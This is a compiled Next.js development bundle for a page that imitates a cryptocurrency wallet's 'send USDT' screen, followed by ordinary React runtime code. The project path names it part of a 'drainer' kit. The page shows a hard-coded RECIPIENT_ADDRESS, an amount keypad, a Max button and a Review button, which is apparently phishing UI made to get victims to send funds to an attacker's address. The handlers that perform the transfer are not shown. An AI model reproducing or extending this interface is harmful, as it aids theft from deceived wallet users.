    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
        className: "fixed inset-0 w-full h-full bg-[#fcfcfd] flex flex-col overflow-hidden font-sans text-[#101014]",
        children: [
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("header", {
                className: "relative h-[70px] shrink-0 border-b border-[#e8e8eb] flex items-center justify-center",
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("button", {
                        type: "button",
                        "aria-label": "Go back",
                        className: "absolute left-4 top-3 h-[44px] w-[44px] rounded-full border border-white bg-[#f5f5f6] flex items-center justify-center",
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("svg", {
                            width: "23",
                            height: "23",
                            viewBox: "0 0 24 24",
                            fill: "none",
                            stroke: "currentColor",
                            strokeWidth: "3",
                            strokeLinecap: "round",
                            strokeLinejoin: "round",
                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                d: "m15 18-6-6 6-6"
                            }, void 0, false, {
                                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                lineNumber: 333,
                                columnNumber: 13
                            }, this)
                        }, void 0, false, {
                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                            lineNumber: 332,
                            columnNumber: 11
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                        lineNumber: 327,
                        columnNumber: 9
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("h1", {
                        className: "text-[20px] leading-none font-bold tracking-[-0.04em]",
                        children: "Amount"
                    }, void 0, false, {
                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                        lineNumber: 336,
                        columnNumber: 9
                    }, this)
                ]
            }, void 0, true, {
                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                lineNumber: 326,
                columnNumber: 7
            }, this),
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("section", {
                className: "min-h-[64px] shrink-0 px-[18px] py-3 border-b border-[#e8e8eb]",
                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("p", {
                    className: "text-[16px] leading-[1.25] font-bold tracking-[-0.025em] break-all",
                    children: [
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                            className: "text-[#90919c]",
                            children: "To: "
                        }, void 0, false, {
                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                            lineNumber: 342,
                            columnNumber: 11
                        }, this),
                        RECIPIENT_ADDRESS
                    ]
                }, void 0, true, {
                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                    lineNumber: 341,
                    columnNumber: 9
                }, this)
            }, void 0, false, {
                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                lineNumber: 340,
                columnNumber: 7
            }, this),
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("main", {
                className: "shrink-0 flex flex-col overflow-hidden px-4 pt-7",
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("input", {
                        type: "text",
                        readOnly: true,
                        placeholder: "0",
                        "aria-label": "USDT amount",
                        className: "w-[150px] sm:w-[180px] md:w-[200px] self-center bg-transparent text-center text-[40px] leading-none font-medium tracking-[-0.06em] text-[#101014] placeholder:text-[#d3d3da] outline-none",
                        value: amount
                    }, void 0, false, {
                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                        lineNumber: 350,
                        columnNumber: 9
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("p", {
                        className: "mt-2 flex items-center justify-center text-[18px] leading-none font-medium",
                        children: [
                            "≈ $",
                            usdValue,
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                className: "ml-1 inline-flex",
                                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("svg", {
                                    width: "21",
                                    height: "24",
                                    viewBox: "0 0 22 25",
                                    fill: "none",
                                    stroke: "currentColor",
                                    strokeWidth: "2.5",
                                    strokeLinecap: "round",
                                    strokeLinejoin: "round",
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                            d: "M6 3v18M2.5 6.5 6 3l3.5 3.5"
                                        }, void 0, false, {
                                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                            lineNumber: 364,
                                            columnNumber: 15
                                        }, this),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                            d: "M16 22V4m-3.5 14.5L16 22l3.5-3.5"
                                        }, void 0, false, {
                                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                            lineNumber: 365,
                                            columnNumber: 15
                                        }, this)
                                    ]
                                }, void 0, true, {
                                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                    lineNumber: 363,
                                    columnNumber: 13
                                }, this)
                            }, void 0, false, {
                                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                lineNumber: 362,
                                columnNumber: 11
                            }, this)
                        ]
                    }, void 0, true, {
                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                        lineNumber: 360,
                        columnNumber: 9
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                        className: "mt-8 flex items-center pb-4",
                        children: [
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                className: "relative h-[42px] w-[42px] shrink-0 rounded-full bg-[#25a77d]",
                                children: [
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("img", {
                                        src: "/tether-usdt.png",
                                        alt: "Tether USDT",
                                        className: "h-full w-full rounded-full object-cover"
                                    }, void 0, false, {
                                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                        lineNumber: 373,
                                        columnNumber: 13
                                    }, this),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                        className: "absolute -right-1 -bottom-0.5 h-[18px] w-[18px] rounded-[5px] bg-[#171719] border-2 border-[#fcfcfd] flex items-center justify-center overflow-hidden",
                                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("img", {
                                            src: "/bnb.png",
                                            alt: "TRON Network",
                                            className: "h-full w-full object-cover"
                                        }, void 0, false, {
                                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                            lineNumber: 379,
                                            columnNumber: 15
                                        }, this)
                                    }, void 0, false, {
                                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                        lineNumber: 378,
                                        columnNumber: 13
                                    }, this)
                                ]
                            }, void 0, true, {
                                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                lineNumber: 372,
                                columnNumber: 11
                            }, this),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                className: "ml-3.5",
                                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("p", {
                                    className: "text-[18px] leading-none font-bold tracking-[-0.035em]",
                                    children: "Tether USDT"
                                }, void 0, false, {
                                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                    lineNumber: 387,
                                    columnNumber: 13
                                }, this)
                            }, void 0, false, {
                                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                lineNumber: 386,
                                columnNumber: 11
                            }, this),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("button", {
                                type: "button",
                                onClick: handleMax,
                                className: "ml-auto h-[44px] min-w-[62px] rounded-full bg-[#eeeeF1] px-3.5 text-[18px] font-medium",
                                children: "Max"
                            }, void 0, false, {
                                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                lineNumber: 389,
                                columnNumber: 11
                            }, this)
                        ]
                    }, void 0, true, {
                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                        lineNumber: 371,
                        columnNumber: 9
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                        className: "grid grid-cols-3 gap-y-6 px-5 pb-3",
                        children: keypadButtons.map((btn)=>/*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("button", {
                                type: "button",
                                onClick: ()=>btn === 'delete' ? handleDelete() : handleDigitPress(btn),
                                "aria-label": btn === 'delete' ? 'Delete last digit' : undefined,
                                className: "h-[25px] text-[23px] leading-none font-medium tracking-[-0.04em] active:opacity-40 flex items-center justify-center",
                                children: btn === 'delete' ? /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("svg", {
                                    width: "27",
                                    height: "22",
                                    viewBox: "0 0 48 40",
                                    fill: "none",
                                    stroke: "currentColor",
                                    strokeWidth: "4",
                                    strokeLinecap: "round",
                                    strokeLinejoin: "round",
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                            d: "M17 5h21a6 6 0 0 1 6 6v18a6 6 0 0 1-6 6H17L4 20 17 5Z"
                                        }, void 0, false, {
                                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                            lineNumber: 410,
                                            columnNumber: 19
                                        }, this),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                            d: "m22 14 10 12M32 14 22 26"
                                        }, void 0, false, {
                                            fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                            lineNumber: 411,
                                            columnNumber: 19
                                        }, this)
                                    ]
                                }, void 0, true, {
                                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                    lineNumber: 409,
                                    columnNumber: 17
                                }, this) : btn
                            }, btn, false, {
                                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                lineNumber: 401,
                                columnNumber: 13
                            }, this))
                    }, void 0, false, {
                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                        lineNumber: 399,
                        columnNumber: 9
                    }, this)
                ]
            }, void 0, true, {
                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                lineNumber: 348,
                columnNumber: 7
            }, this),
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                className: "shrink-0 px-4 pt-7 pb-3",
                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("button", {
                    disabled: !hasAmount || isProcessing,
                    onClick: handleReview,
                    className: `w-full h-[54px] rounded-full text-[19px] font-bold transition-all flex items-center justify-center gap-2 ${hasAmount && !isProcessing ? 'bg-[#3d30ff] text-white cursor-pointer active:scale-[0.99]' : 'bg-[#f0f0f2] text-[#d2d2d9] cursor-not-allowed'}`,
                    children: isProcessing ? /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["Fragment"], {
                        children: [
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("svg", {
                                className: "animate-spin h-5 w-5",
                                viewBox: "0 0 24 24",
                                children: [
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("circle", {
                                        className: "opacity-25",
                                        cx: "12",
                                        cy: "12",
                                        r: "10",
                                        stroke: "currentColor",
                                        strokeWidth: "4",
                                        fill: "none"
                                    }, void 0, false, {
                                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                        lineNumber: 435,
                                        columnNumber: 17
                                    }, this),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("path", {
                                        className: "opacity-75",
                                        fill: "currentColor",
                                        d: "M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4zm2 5.291A7.962 7.962 0 014 12H0c0 3.042 1.135 5.824 3 7.938l3-2.647z"
                                    }, void 0, false, {
                                        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                        lineNumber: 444,
                                        columnNumber: 17
                                    }, this)
                                ]
                            }, void 0, true, {
                                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                                lineNumber: 434,
                                columnNumber: 15
                            }, this),
                            "Processing..."
                        ]
                    }, void 0, true) : 'Review'
                }, void 0, false, {
                    fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                    lineNumber: 423,
                    columnNumber: 9
                }, this)
            }, void 0, false, {
                fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
                lineNumber: 422,
                columnNumber: 7
            }, this)
        ]
    }, void 0, true, {
        fileName: "[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/app/page.tsx",
        lineNumber: 324,
        columnNumber: 5
    }, this);
}
_s(Home, "G3TUNHMZmrx48jW8x50NUJoWXk4=");
_c = Home;
var _c;
__turbopack_context__.k.register(_c, "Home");
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/node_modules/next/dist/compiled/react/cjs/react-jsx-dev-runtime.development.js [app-client] (ecmascript)", ((__turbopack_context__, module, exports) => {
"use strict";

/**
 * @license React
 * react-jsx-dev-runtime.development.js
 *
 * Copyright (c) Meta Platforms, Inc. and affiliates.
 *
 * This source code is licensed under the MIT license found in the
 * LICENSE file in the root directory of this source tree.
 */ var __TURBOPACK__imported__module__$5b$project$5d2f$iCloud__Drive__$28$Archive$292f$Documents$2f$drainerS$2f$Doc$2f$trust$2d$newUi$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$build$2f$polyfills$2f$process$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__ = /*#__PURE__*/ __turbopack_context__.i("[project]/iCloud Drive (Archive)/Documents/drainerS/Doc/trust-newUi/TRON/node_modules/next/dist/build/polyfills/process.js [app-client] (ecmascript)");
"use strict";
"production" !== ("TURBOPACK compile-time value", "development") && function() {
    function getComponentNameFromType(type) {
        if (null == type) return null;
        if ("function" === typeof type) return type.$$typeof === REACT_CLIENT_REFERENCE ? null : type.displayName || type.name || null;
        if ("string" === typeof type) return type;
        switch(type){
            case REACT_FRAGMENT_TYPE:
                return "Fragment";
            case REACT_PROFILER_TYPE:
                return "Profiler";
            case REACT_STRICT_MODE_TYPE:
                return "StrictMode";
            case REACT_SUSPENSE_TYPE:
                return "Suspense";
            case REACT_SUSPENSE_LIST_TYPE:
                return "SuspenseList";
            case REACT_ACTIVITY_TYPE:
                return "Activity";
            case REACT_VIEW_TRANSITION_TYPE:
                return "ViewTransition";
        }
        if ("object" === typeof type) switch("number" === typeof type.tag && console.error("Received an unexpected object in getComponentNameFromType(). This is likely a bug in React. Please file an issue."), type.$$typeof){
            case REACT_PORTAL_TYPE:
                return "Portal";
            case REACT_CONTEXT_TYPE:
                return type.displayName || "Context";
            case REACT_CONSUMER_TYPE:
                return (type._context.displayName || "Context") + ".Consumer";
            case REACT_FORWARD_REF_TYPE:
                var innerType = type.render;
                type = type.displayName;
                type || (type = innerType.displayName || innerType.name || "", type = "" !== type ? "ForwardRef(" + type + ")" : "ForwardRef");
                return type;
            case REACT_MEMO_TYPE:
                return innerType = type.displayName || null, null !== innerType ? innerType : getComponentNameFromType(type.type) || "Memo";
            case REACT_LAZY_TYPE:
                innerType = type._payload;
                type = type._init;
                try {
                    return getComponentNameFromType(type(innerType));
                } catch (x) {}
        }
        return null;
    }
    function testStringCoercion(value) {
        return "" + value;
    }
    function checkKeyStringCoercion(value) {
        try {
            testStringCoercion(value);
            var JSCompiler_inline_result = !1;
        } catch (e) {
            JSCompiler_inline_result = !0;
        }
        if (JSCompiler_inline_result) {
            JSCompiler_inline_result = console;
            var JSCompiler_temp_const = JSCompiler_inline_result.error;
            var JSCompiler_inline_result$jscomp$0 = "function" === typeof Symbol && Symbol.toStringTag && value[Symbol.toStringTag] || value.constructor.name || "Object";
            JSCompiler_temp_const.call(JSCompiler_inline_result, "The provided key is an unsupported type %s. This value must be coerced to a string before using it here.", JSCompiler_inline_result$jscomp$0);
            return testStringCoercion(value);
        }
    }
    function getTaskName(type) {
        if (type === REACT_FRAGMENT_TYPE) return "<>";
        if ("object" === typeof type && null !== type && type.$$typeof === REACT_LAZY_TYPE) return "<...>";
        try {
            var name = getComponentNameFromType(type);
            return name ? "<" + name + ">" : "<...>";
        } catch (x) {
            return "<...>";
        }
    }
    function getOwner() {
        var dispatcher = ReactSharedInternals.A;
        return null === dispatcher ? null : dispatcher.getOwner();
    }
    function UnknownOwner() {
        return Error("react-stack-top-frame");
    }
    function hasValidKey(config) {
        if (hasOwnProperty.call(config, "key")) {
            var getter = Object.getOwnPropertyDescriptor(config, "key").get;
            if (getter && getter.isReactWarning) return !1;
        }
        return void 0 !== config.key;
    }
    function defineKeyPropWarningGetter(props, displayName) {
        function warnAboutAccessingKey() {
            specialPropKeyWarningShown || (specialPropKeyWarningShown = !0, console.error("%s: `key` is not a prop. Trying to access it will result in `undefined` being returned. If you need to access the same value within the child component, you should pass it as a different prop. (https://react.dev/link/special-props)", displayName));
        }
        warnAboutAccessingKey.isReactWarning = !0;
        Object.defineProperty(props, "key", {
